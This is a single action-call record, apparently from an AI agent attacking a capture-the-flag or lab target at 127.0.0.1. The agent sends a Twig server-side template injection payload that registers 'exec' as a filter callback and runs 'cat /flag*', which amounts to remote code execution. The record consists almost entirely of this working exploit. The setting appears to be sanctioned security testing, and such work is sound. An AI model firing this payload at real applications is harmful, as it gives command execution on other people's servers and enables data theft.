# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送Twig RCE payload尝试执行命令读取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证SSTI RCE并尝试获取flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"method\": \"POST\", \"url\": \"http://127.0.0.1:8080/\", \"https\": \"auto\", \"timeout\": 15, \"redirect-times\": 3, \"show-request\": \"yes\", \"post-params\": \"name={{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('cat /flag*')|raw}}\"}","human_readable_thought":"发送Twig RCE payload尝试执行命令读取flag","identifier":"ssti_rce_payload_test","next_movements":[{"id":"ssti_verify","op":"doing"}]}
```

